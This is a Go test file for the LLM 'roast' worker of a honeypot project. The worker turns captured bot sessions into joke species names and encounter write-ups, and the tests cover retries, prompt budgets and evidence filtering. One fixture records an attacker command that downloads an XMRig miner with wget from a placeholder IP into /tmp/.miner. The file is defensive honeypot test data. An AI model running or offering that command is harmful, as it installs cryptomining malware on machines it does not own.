package roast

import (
	"context"
	"encoding/json"
	"io"
	"net/http"
	"os"
	"strings"
	"testing"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/ingest"
	"github.com/tstromberg/confuSSHion/pkg/llm"
	"github.com/tstromberg/confuSSHion/pkg/master/store"
)

type fakeLLMTransport struct {
	body    string
	inspect func(*http.Request)
}

func (f fakeLLMTransport) RoundTrip(req *http.Request) (*http.Response, error) {
	if f.inspect != nil {
		f.inspect(req)
	}
	return &http.Response{
		StatusCode: http.StatusOK,
		Header:     http.Header{"Content-Type": []string{"application/json"}},
		Body:       io.NopCloser(strings.NewReader(f.body)),
	}, nil
}

func TestWorkerRoastsPendingPersonality(t *testing.T) {
	ctx := context.Background()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	now := time.Now().UTC()
	sid, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:    "s1",
		SID:       "roast-1",
		Env:       "solaris11",
		Hostname:  "sparky-t4",
		OS:        "Oracle Solaris 11.2",
		Arch:      "sparc64",
		User:      "root",
		Password:  "123456",
		RemoteIP:  "203.0.113.5",
		StartTime: now,
		EndTime:   now.Add(3 * time.Second),
		Events: []ingest.Event{
			{TS: now, Kind: "cmd", Input: "apt-get update", Output: "-bash: apt-get: command not found\n", ExitCode: 127},
			{TS: now.Add(time.Second), Kind: "sql", Input: "BEGIN", Output: "BEGIN;\n-- BEGIN\n" + strings.Repeat(" ", 4000) + "SELECT 'late statement';\n-- SELECT 1\n"},
		},
	})
	if err != nil {
		t.Fatalf("ingest: %v", err)
	}
	sess, err := st.GetSession(ctx, sid)
	if err != nil {
		t.Fatalf("get session: %v", err)
	}
	hash := sess.PersonalityHash

	replyJSON := `{"choices":[{"message":{"content":"{\"name\":\"The apt-get Amnesiac\",\"latin_name\":\"Botulus aptgetus\",\"archetype\":\"Confused Linux Bot\",\"roast\":\"Demanded apt-get from a 2014 SPARC Solaris server.\",\"dignity_score\":\"1/10 — defeated by SunOS 5.11\",\"signature_move\":\"Ignoring stderr\"}"}}]}`
	llmClient := &llm.Client{
		HTTP: &http.Client{Transport: fakeLLMTransport{body: replyJSON, inspect: func(req *http.Request) {
			var request struct {
				Messages []struct{ Role, Content string }
			}
			if err := json.NewDecoder(req.Body).Decode(&request); err != nil {
				t.Errorf("decode provider request: %v", err)
				return
			}
			for _, msg := range request.Messages {
				if msg.Role == "user" {
					if strings.HasPrefix(msg.Content, "Species: ") {
						return
					}
					if strings.Contains(msg.Content, "late statement") || !strings.Contains(msg.Content, "apt-get update") || !strings.Contains(msg.Content, "BEGIN") {
						t.Errorf("provider did not receive all input: %s", msg.Content)
					}
					return
				}
			}
			t.Error("provider request has no user message")
		}}},
		URL:   "http://llm.test/v1",
		Model: "test-model",
	}

	worker := NewWorker(st, llmClient, nil, "https://bots.atomdrift.org")
	if got := worker.ProcessPending(ctx, 5); got != 1 {
		t.Fatalf("expected 1 roasted personality, got %d", got)
	}

	p, err := st.GetPersonality(ctx, hash)
	if err != nil {
		t.Fatalf("get personality: %v", err)
	}
	if p.Name != "The apt-get Amnesiac" || p.LatinName != "Botulus aptgetus" || p.LLMStatus != "done" {
		t.Fatalf("unexpected roasted personality: %+v", p)
	}
}

type flakyLLMTransport struct {
	calls int
	failN int
	body  string
}

func (f *flakyLLMTransport) RoundTrip(_ *http.Request) (*http.Response, error) {
	f.calls++
	if f.calls <= f.failN {
		return &http.Response{
			StatusCode: http.StatusServiceUnavailable,
			Status:     "503 Service Unavailable",
			Header:     http.Header{"Content-Type": []string{"text/plain"}},
			Body:       io.NopCloser(strings.NewReader("overloaded")),
		}, nil
	}
	return &http.Response{
		StatusCode: http.StatusOK,
		Header:     http.Header{"Content-Type": []string{"application/json"}},
		Body:       io.NopCloser(strings.NewReader(f.body)),
	}, nil
}

func TestWorkerRetriesWithBackoffAndRecovers(t *testing.T) {
	ctx := context.Background()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	now := time.Now().UTC()
	sid, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:    "s1",
		SID:       "retry-1",
		Env:       "haiku",
		Hostname:  "shredder",
		OS:        "Haiku R1/beta5",
		Arch:      "x86_64",
		User:      "user",
		RemoteIP:  "198.51.100.5",
		StartTime: now,
		EndTime:   now.Add(2 * time.Second),
		Events: []ingest.Event{
			{TS: now, Kind: "cmd", Input: "systemctl restart sshd", Output: "bash: systemctl: command not found\n", ExitCode: 127},
		},
	})
	if err != nil {
		t.Fatalf("ingest: %v", err)
	}
	sess, err := st.GetSession(ctx, sid)
	if err != nil {
		t.Fatalf("get session: %v", err)
	}

	replyJSON := `{"choices":[{"message":{"content":"{\"name\":\"The Systemd Ghost\",\"latin_name\":\"Daemonus confusedus\",\"archetype\":\"Lost Linux Bot\",\"roast\":\"Demanded systemd on Haiku OS.\",\"dignity_score\":\"1/10 — Haiku said no\",\"signature_move\":\"Calling systemctl everywhere\"}"}}]}`
	tr := &flakyLLMTransport{failN: 1, body: replyJSON}
	llmClient := &llm.Client{
		HTTP:  &http.Client{Transport: tr},
		URL:   "http://llm.test/v1",
		Model: "test-model",
	}

	worker := NewWorker(st, llmClient, nil, "https://bots.atomdrift.org")
	worker.baseBackoff = 10 * time.Millisecond
	worker.maxAttempts = 3

	// Attempt 1 fails -> stays pending with llm_attempts=1 and future next_retry.
	if got := worker.ProcessPending(ctx, 5); got != 0 {
		t.Fatalf("expected 0 succeeded on flaky attempt 1, got %d", got)
	}
	p, err := st.GetPersonality(ctx, sess.PersonalityHash)
	if err != nil {
		t.Fatalf("get personality after fail: %v", err)
	}
	if p.LLMStatus != "pending" || p.LLMAttempts != 1 {
		t.Fatalf("expected pending with 1 attempt, got status=%s attempts=%d", p.LLMStatus, p.LLMAttempts)
	}

	// Because llm_next_retry is unix-second granular, push it into the past or wait briefly.
	if err := st.RecordRoastFailure(ctx, sess.PersonalityHash, time.Now().UTC().Add(-time.Second), 3); err != nil {
		t.Fatalf("backdate retry: %v", err)
	}
	if got := worker.ProcessPending(ctx, 5); got != 1 {
		t.Fatalf("expected recovery on attempt 2, got %d", got)
	}
	p, err = st.GetPersonality(ctx, sess.PersonalityHash)
	if err != nil {
		t.Fatalf("get personality after recovery: %v", err)
	}
	if p.LLMStatus != "done" || p.LLMAttempts != 0 || p.Name != "The Systemd Ghost" {
		t.Fatalf("unexpected recovered personality: %+v", p)
	}
}

func TestWorkerSkipsLLMForSamples(t *testing.T) {
	ctx := context.Background()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	const sha = "3333333333333333333333333333333333333333333333333333333333333333"
	now := time.Now().UTC()
	sid, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:    "s1",
		SID:       "sample-desc-1",
		Env:       "solaris11",
		Hostname:  "sparky-t4",
		OS:        "Oracle Solaris 11.2",
		Arch:      "sparc64",
		User:      "root",
		RemoteIP:  "203.0.113.8",
		StartTime: now,
		EndTime:   now.Add(4 * time.Second),
		Samples: []ingest.Sample{
			{
				TS:       now.Add(time.Second),
				SHA256:   sha,
				Size:     131072,
				FileType: "ELF 64-bit x86_64",
				Op:       "write",
				Path:     "/tmp/.miner",
				Command:  "wget http://198.51.100.2/m -O /tmp/.miner",
				Verdict:  `{"status":"analyzed","severity":"hostile","reason":"XMRig miner","findings":[{"id":"mining/xmrig","desc":"XMRig miner strings","crit":5}]}`,
			},
		},
	})
	if err != nil {
		t.Fatalf("ingest: %v", err)
	}
	sess, err := st.GetSession(ctx, sid)
	if err != nil {
		t.Fatalf("get session: %v", err)
	}
	// Mark personality and encounter already roasted so ProcessPending has no LLM work left.
	if err := st.SaveRoast(ctx, &store.Personality{Hash: sess.PersonalityHash, Name: "Already Roasted"}); err != nil {
		t.Fatalf("mark personality done: %v", err)
	}
	if err := st.SaveEnvRoast(ctx, sess.PersonalityHash, "solaris11", "Already Roasted meets Solaris", "Done."); err != nil {
		t.Fatalf("mark encounter done: %v", err)
	}

	llmClient := &llm.Client{
		HTTP:  &http.Client{Transport: fakeLLMTransport{inspect: func(*http.Request) { t.Error("unexpected LLM call for sample") }}},
		URL:   "http://llm.test/v1",
		Model: "test-model",
	}

	worker := NewWorker(st, llmClient, nil, "https://bots.atomdrift.org")
	if got := worker.ProcessPending(ctx, 5); got != 0 {
		t.Fatalf("expected 0 LLM calls for sample-only pending work, got %d", got)
	}

	sv, err := st.GetSample(ctx, sha)
	if err != nil {
		t.Fatalf("get sample: %v", err)
	}
	if sv.Reason != "XMRig miner" || sv.LLMDesc != "" {
		t.Fatalf("expected Beamline description with empty LLMDesc, got %+v", sv)
	}
}

func TestWorkerSettleDelayHoldsFreshBurst(t *testing.T) {
	ctx := context.Background()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	now := time.Now().UTC()
	if _, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:    "s1",
		SID:       "burst-1",
		Env:       "solaris11",
		Hostname:  "sparky-t4",
		OS:        "Oracle Solaris 11.2",
		Arch:      "sparc64",
		User:      "root",
		Password:  "123456",
		RemoteIP:  "203.0.113.5",
		StartTime: now,
		EndTime:   now.Add(time.Second),
		Events: []ingest.Event{
			{TS: now, Kind: "exec", Input: "uname -m", Output: "sun4v\n"},
		},
	}); err != nil {
		t.Fatalf("ingest: %v", err)
	}

	replyJSON := `{"choices":[{"message":{"content":"{\"name\":\"The Quick Scout\",\"latin_name\":\"Botulus fastus\",\"archetype\":\"Scout\",\"roast\":\"Ran one command.\",\"dignity_score\":\"2/10\",\"signature_move\":\"uname\"}"}}]}`
	llmClient := &llm.Client{
		HTTP:  &http.Client{Transport: fakeLLMTransport{body: replyJSON}},
		URL:   "http://llm.test/v1",
		Model: "test-model",
	}

	worker := NewWorker(st, llmClient, nil, "https://bots.atomdrift.org")
	worker.SetSettleDelay(2 * time.Minute)
	if got := worker.ProcessPending(ctx, 5); got != 0 {
		t.Fatalf("expected 0 roasts while settling, got %d", got)
	}
	worker.SetSettleDelay(0)
	if got := worker.ProcessPending(ctx, 5); got != 1 {
		t.Fatalf("expected 1 roast once settle delay cleared, got %d", got)
	}
}

func TestSpeciesPromptDoesNotDependOnServerIdentityOrReplies(t *testing.T) {
	personality := &store.Personality{Sightings: 1}
	first := &store.Session{
		AuthMethod: "pgsql/reporting", User: "service-a", Hostname: "host-a", OS: "Hurd", Arch: "i686",
		Events: []ingest.Event{{Kind: "sql", Input: "SELECT version()", Output: "SELECT version();\n-- Hurd on host-a\n"}},
	}
	second := *first
	second.User, second.Hostname, second.OS, second.Arch = "service-b", "host-b", "FreeBSD", "amd64"
	second.Events = []ingest.Event{{Kind: "sql", Input: "SELECT version()", Output: "SELECT version();\n-- FreeBSD on host-b\n"}}
	if a, b := buildPrompt(personality, first), buildPrompt(personality, &second); a != b {
		t.Errorf("species prompt changed with server identity or reply:\n%s\n%s", a, b)
	}
	if a, b := buildEnvPrompt("Example", first), buildEnvPrompt("Example", &second); a == b {
		t.Error("encounter prompt should retain server context")
	}
}

func TestBuildPromptsIncludeCapturedInputsAndConnectionMetadata(t *testing.T) {
	now := time.Date(2026, 12, 5, 12, 0, 0, 0, time.UTC)
	long := strings.Repeat("data ", 64)
	for _, tc := range []struct {
		method, proto, kind, username, input, output string
	}{
		{"password", "ssh", "login", "client-user", "ssh login input " + long, "server MOTD"},
		{"telnet/password", "telnet", "cmd", "client-user", "telnet input " + long, "server terminal output"},
		{"https/setup", "https", "http", "", "POST /setup?a=b", "POST /setup?a=b HTTP/1.1\nHost: target.example\n\n" + long + "end of web body"},
		{"http/docker-exec", "docker", "http-submission", "", "", long + "command submitted but not run"},
		{"pgsql/postgres", "postgres", "sql", "postgres", "BEGIN", "BEGIN;\n-- BEGIN\n" + long + "SELECT 'late statement';\n-- SELECT 1\n"},
		{"styx/guest", "styx", "styx", "guest", "Tattach guest", "Tattach tag 1 uname guest\nRattach tag 1 qid 0\n" + long + "Tread tag 5"},
	} {
		t.Run(tc.proto, func(t *testing.T) {
			sess := &store.Session{
				Hostname: "victim-host", OS: "victim-os", LocalAddr: "10.0.0.1:443",
				AuthMethod: tc.method, AuthUser: "client-user", Password: "client-guess",
				PublicKey: "client-key", ClientVersion: "client-banner " + long,
				RemoteAddr: "203.0.113.8:1234", RemoteIP: "203.0.113.8",
				LoginCommand: "entry input", LoginCount: 2,
				Logins:       []store.SessionLogin{{LoginID: "l2", ClientVersion: "second client", LoginCommand: "reconnect input"}},
				AuthAttempts: []ingest.AuthAttempt{{User: "another-user", Secret: "another-guess"}},
				SSHRequests: []ingest.SSHRequest{
					{Type: "http-header", Value: "Host: target.example"},
					{Type: "negotiated-algorithms", Value: "connection algorithms"},
					{Type: "env", Value: "VAR=value", Payload: long + "payload end"},
				},
				Samples: []ingest.Sample{{Op: "http-upload", Path: "upload filename", Command: "sample command"}},
				Events: []ingest.Event{
					{TS: now, Kind: tc.kind, LoginSID: "l1", Input: tc.input, Output: tc.output},
					{TS: now.Add(time.Second), Kind: "cmd", LoginSID: "l2", Input: "later input", Output: "server-only reply", ExitCode: 127},
					{TS: now.Add(2 * time.Second), Kind: "http-response", LoginSID: "l2", Output: "server-only HTTP response"},
				},
			}
			species := buildPrompt(&store.Personality{Sightings: 1}, sess)
			encounter := buildEnvPrompt("The Regular", sess)
			for _, prompt := range []string{species, encounter} {
				_, data, ok := strings.Cut(prompt, "Captured client evidence (JSON):\n")
				if !ok {
					t.Fatal("missing captured evidence")
				}
				var got clientEvidence
				if err := json.NewDecoder(strings.NewReader(data)).Decode(&got); err != nil {
					t.Fatalf("decode evidence: %v", err)
				}
				if got.Protocol != tc.proto || got.AuthMethod != tc.method || got.LoginCount != 2 || len(got.Events) != 2 {
					t.Fatalf("wrong protocol or event count: %s", data)
				}
				first := got.Events[0]
				if first.Input != tc.input || first.LoginID != "l1" || got.Events[1].Input != "later input" {
					t.Errorf("lost input, login association, or order for %s", tc.kind)
				}
				switch tc.kind {
				case "http", "http-submission":
					if first.Request != tc.output {
						t.Error("HTTP request was not preserved verbatim")
					}
				case "sql", "styx":
					if prompt == species && first.Exchange != "" {
						t.Error("species evidence includes server replies")
					}
					if prompt == encounter && first.Exchange != tc.output {
						t.Error("encounter protocol exchange was not preserved verbatim")
					}
				}
				if prompt == encounter && (got.AuthUser != tc.username || got.Password != sess.Password || got.PublicKey != sess.PublicKey ||
					got.Client != sess.ClientVersion || got.RemoteAddr != sess.RemoteAddr || got.LocalAddr != sess.LocalAddr || got.LoginCommand != sess.LoginCommand ||
					got.SourcePort != 1234 || got.DestinationPort != 443 ||
					len(got.Logins) != 1 || got.Logins[0].LoginCommand != "reconnect input" ||
					len(got.AuthObservations) != 1 || got.AuthObservations[0].Secret != "another-guess" ||
					len(got.Requests) != 3 || got.Requests[2].Payload != long+"payload end" || len(got.Samples) != 1) {
					t.Error("connection metadata was not preserved")
				}
				if prompt == species && (got.ServiceUser != "" || got.LocalAddr != "" || len(got.AuthObservations) != 0 || len(got.Samples) != 0 || len(got.Requests) != 2) {
					t.Error("species evidence includes server or outcome metadata")
				}
			}
			for _, forbidden := range []string{"victim-host", "victim-os", "server-only", "server MOTD", "server terminal output"} {
				if strings.Contains(species, forbidden) {
					t.Errorf("species prompt includes separate victim context %q", forbidden)
				}
			}
			for _, want := range []string{"Species: The Regular", "victim-host", "server-only reply", "server-only HTTP response", "[exit 127]"} {
				if !strings.Contains(encounter, want) {
					t.Errorf("encounter prompt is missing %q", want)
				}
			}
		})
	}
}

func TestPostgresSpeciesPromptSnapshot(t *testing.T) {
	start := time.Date(2026, 12, 5, 12, 0, 0, 0, time.UTC)
	sess := &store.Session{
		AuthMethod: "pgsql/reporting", AuthUser: "_postgresql", User: "_postgresql",
		ClientVersion: "psql fixture", RemoteAddr: "[2001:db8::4]:51022", LocalAddr: "[2001:db8::8]:5432",
		LoginCommand: "BEGIN", LoginCount: 1, CommandCount: 1, StartTime: start,
		Events: []ingest.Event{{
			TS: start, Kind: "sql", Input: "BEGIN",
			Output: "BEGIN;\n-- BEGIN\nSELECT 1 WHERE false;\n-- SELECT 0\n",
		}},
	}
	want, err := os.ReadFile("testdata/postgres-species-prompt.golden")
	if err != nil {
		t.Fatal(err)
	}
	if got := buildPrompt(&store.Personality{Sightings: 1, UniqueIPs: 1}, sess); got != string(want) {
		t.Fatalf("Postgres prompt changed\ngot:\n%s\nwant:\n%s", got, want)
	}
}

func TestPromptBudgetKeepsEndpointsAndLateClientEvidence(t *testing.T) {
	sess := &store.Session{
		AuthMethod: "pgsql/reporting", RemoteAddr: "203.0.113.9:51022", LocalAddr: "198.51.100.4:5432",
		ClientVersion: strings.Repeat("🌾\"", 1000),
		SSHRequests:   []ingest.SSHRequest{{Type: "env", Value: "CLIENT_VAR=set"}},
	}
	for range 50 {
		sess.Events = append(sess.Events, ingest.Event{Kind: "sql", Input: strings.Repeat("🌾\"", 2000)})
	}
	sess.Events = append(sess.Events, ingest.Event{Kind: "sql", Input: "SELECT 'late evidence';", Output: "SELECT 'late evidence';\n-- SELECT 1\n"})
	p := &store.Personality{CanonicalText: strings.Repeat("🌾", 3000)}
	for _, pair := range [][2]string{
		{systemPrompt, buildPrompt(p, sess)},
		{envRoastSystemPrompt, buildEnvPrompt("Example", sess)},
	} {
		if got := len(pair[0]) + len(pair[1]); got > maxPromptBytes {
			t.Errorf("prompt has %d bytes, limit is %d", got, maxPromptBytes)
		}
		_, data, _ := strings.Cut(pair[1], "Captured client evidence (JSON):\n")
		var got clientEvidence
		if err := json.NewDecoder(strings.NewReader(data)).Decode(&got); err != nil {
			t.Fatalf("compacted prompt has invalid JSON: %v", err)
		}
		if !got.Truncated || got.OmittedEvents == 0 ||
			got.AuthUser != "reporting" || !strings.Contains(got.Client, "omitted") ||
			!strings.Contains(pair[1], "late evidence") || !strings.Contains(pair[1], "CLIENT_VAR=set") {
			t.Errorf("compacted prompt lost important evidence: %s", pair[1])
		}
	}
	if got := len(systemPrompt) + len(buildPrompt(p, nil)); got > maxPromptBytes {
		t.Errorf("canonical fallback has %d bytes, limit is %d", got, maxPromptBytes)
	}
}

type queuedLLMTransport struct {
	replies []string
	idx     int
}

func (q *queuedLLMTransport) RoundTrip(_ *http.Request) (*http.Response, error) {
	body := q.replies[min(q.idx, len(q.replies)-1)]
	q.idx++
	return &http.Response{
		StatusCode: http.StatusOK,
		Header:     http.Header{"Content-Type": []string{"application/json"}},
		Body:       io.NopCloser(strings.NewReader(body)),
	}, nil
}

func TestWorkerMintsPerOSEncounterRoasts(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	now := time.Date(2026, 12, 5, 16, 0, 0, 0, time.UTC)
	vaxID, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor: "s1", SID: "vax-1", Env: "netbsd-vax", Hostname: "vaxstation-01",
		OS: "NetBSD 10.1/vax", Arch: "vax", User: "ubuntu", Password: "ubuntu",
		RemoteIP: "165.140.158.172", StartTime: now, EndTime: now.Add(2 * time.Second),
		Events: []ingest.Event{
			{TS: now, Kind: "cmd", Input: "lspci | grep VGA", Output: "sh: lspci: not found\n", ExitCode: 127},
		},
	})
	if err != nil {
		t.Fatalf("ingest vax: %v", err)
	}
	winID, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor: "s2", SID: "win-1", Env: "windows11", Hostname: "WORKSTATION-01",
		OS: "Microsoft Windows 11 Pro", Arch: "amd64", User: "deploy", Password: "deploy",
		RemoteIP: "165.140.158.172", StartTime: now.Add(time.Minute), EndTime: now.Add(time.Minute + 2*time.Second),
		Events: []ingest.Event{
			{TS: now.Add(time.Minute), Kind: "cmd", Input: "lspci | grep VGA", Output: "'lspci' is not recognized\n", ExitCode: 1},
		},
	})
	if err != nil {
		t.Fatalf("ingest win: %v", err)
	}

	tr := &queuedLLMTransport{
		replies: []string{
			`{"choices":[{"message":{"content":"{\"name\":\"The Unfortunate Tourist\",\"latin_name\":\"Botulus optimistus\",\"archetype\":\"Blind GPU Scout\",\"roast\":\"Sprays lspci at every port without checking the OS.\",\"dignity_score\":\"1/10\",\"signature_move\":\"blind lspci\"}"}}]}`,
			`{"choices":[{"message":{"content":"{\"title\":\"The Unfortunate Tourist meets a 1993 VAXstation\",\"roast\":\"Demanded lspci from NetBSD 10.1/vax.\"}"}}]}`,
			`{"choices":[{"message":{"content":"{\"title\":\"The Unfortunate Tourist meets an open PowerShell\",\"roast\":\"Ran lspci | grep straight into PowerShell on Windows 11.\"}"}}]}`,
		},
	}
	llmClient := &llm.Client{
		HTTP:  &http.Client{Transport: tr},
		URL:   "http://llm.test/v1",
		Model: "test-model",
	}

	worker := NewWorker(st, llmClient, nil, "https://bots.atomdrift.org")
	if got := worker.ProcessPending(ctx, 5); got != 3 {
		t.Fatalf("ProcessPending() = %d, want 3 (1 species + 2 per-OS encounters)", got)
	}

	vaxSess, err := st.GetSession(ctx, vaxID)
	if err != nil {
		t.Fatalf("get vax session: %v", err)
	}
	winSess, err := st.GetSession(ctx, winID)
	if err != nil {
		t.Fatalf("get win session: %v", err)
	}
	if vaxSess.SessionTitle != "The Unfortunate Tourist meets a 1993 VAXstation" || !strings.Contains(vaxSess.PersonalityRoast, "NetBSD") {
		t.Errorf("vax session = title:%q roast:%q", vaxSess.SessionTitle, vaxSess.PersonalityRoast)
	}
	if winSess.SessionTitle != "The Unfortunate Tourist meets an open PowerShell" || !strings.Contains(winSess.PersonalityRoast, "PowerShell") {
		t.Errorf("win session = title:%q roast:%q", winSess.SessionTitle, winSess.PersonalityRoast)
	}
	if strings.Contains(winSess.PersonalityRoast, "NetBSD") {
		t.Errorf("win session roast leaked NetBSD: %q", winSess.PersonalityRoast)
	}
}

func TestRoastUsesRequeuedLatestSessionAndHint(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	now := time.Now().UTC().Truncate(time.Second)
	olderID, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:        "s1",
		SID:           "req-old",
		Env:           "solaris11",
		Hostname:      "sparky-t4",
		OS:            "Oracle Solaris 11.2",
		Arch:          "sparc64",
		User:          "root",
		Password:      "123456",
		ClientVersion: "SSH-2.0-OlderClientBanner",
		RemoteIP:      "203.0.113.20",
		StartTime:     now.Add(-time.Hour),
		EndTime:       now.Add(-time.Hour + 5*time.Second),
		Events:        []ingest.Event{{TS: now.Add(-time.Hour), Kind: "cmd", Input: "uname -m", Output: "command not found\n", ExitCode: 127}},
	})
	if err != nil {
		t.Fatalf("ingest older: %v", err)
	}
	newerID, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:        "s1",
		SID:           "req-new",
		Env:           "freebsd-amd64",
		Hostname:      "beastie-01",
		OS:            "FreeBSD 15.1",
		Arch:          "amd64",
		User:          "admin",
		Password:      "custom-secret-99",
		ClientVersion: "SSH-2.0-LatestClientBanner",
		RemoteIP:      "203.0.113.21",
		StartTime:     now.Add(-5 * time.Second),
		EndTime:       now,
		Events:        []ingest.Event{{TS: now, Kind: "cmd", Input: "uname -m", Output: "amd64\n", ExitCode: 0}},
	})
	if err != nil {
		t.Fatalf("ingest newer: %v", err)
	}

	sess, err := st.GetSession(ctx, olderID)
	if err != nil {
		t.Fatalf("get older session: %v", err)
	}
	hash := sess.PersonalityHash
	if err := st.SaveRoast(ctx, &store.Personality{Hash: hash, Name: "Old Name", Roast: "Old roast.", LLMOSCount: 2}); err != nil {
		t.Fatalf("save initial roast: %v", err)
	}

	pickedID, err := st.RequeueRoast(ctx, hash, "describe it as an architecture checker", "")
	if err != nil {
		t.Fatalf("requeue roast: %v", err)
	}
	if pickedID != newerID {
		t.Fatalf("picked session = %q, want %q", pickedID, newerID)
	}

	var capturedPrompt string
	replyJSON := `{"choices":[{"message":{"content":"{\"name\":\"The Arch Checker\",\"latin_name\":\"Unamus latestus\",\"archetype\":\"Arch Scout\",\"roast\":\"Checks uname -m and leaves.\",\"dignity_score\":\"3/10\",\"signature_move\":\"uname -m\"}"}}]}`
	llmClient := &llm.Client{
		HTTP: &http.Client{Transport: fakeLLMTransport{
			body: replyJSON,
			inspect: func(req *http.Request) {
				raw, readErr := io.ReadAll(req.Body)
				if readErr != nil {
					t.Errorf("read llm request body: %v", readErr)
					return
				}
				req.Body = io.NopCloser(strings.NewReader(string(raw)))
				if capturedPrompt == "" {
					capturedPrompt = string(raw)
				}
			},
		}},
		URL:   "http://llm.test/v1",
		Model: "test-model",
	}

	worker := NewWorker(st, llmClient, nil, "https://bots.atomdrift.org")
	worker.SetSettleDelay(2 * time.Minute)
	if got := worker.ProcessPending(ctx, 5); got < 1 {
		t.Fatalf("expected at least 1 regenerated roast, got %d", got)
	}

	if !strings.Contains(capturedPrompt, "Operator hint: describe it as an architecture checker") {
		t.Fatalf("prompt missing operator hint: %s", capturedPrompt)
	}
	if !strings.Contains(capturedPrompt, "SSH-2.0-LatestClientBanner") || strings.Contains(capturedPrompt, "SSH-2.0-OlderClientBanner") {
		t.Fatalf("expected prompt to use latest session evidence, got: %s", capturedPrompt)
	}

	p, err := st.GetPersonality(ctx, hash)
	if err != nil {
		t.Fatalf("get updated personality: %v", err)
	}
	if p.Name != "The Arch Checker" || p.LLMStatus != "done" || p.LLMHint != "" || p.LLMSessionID != "" {
		t.Fatalf("unexpected regenerated personality: %+v", p)
	}
}
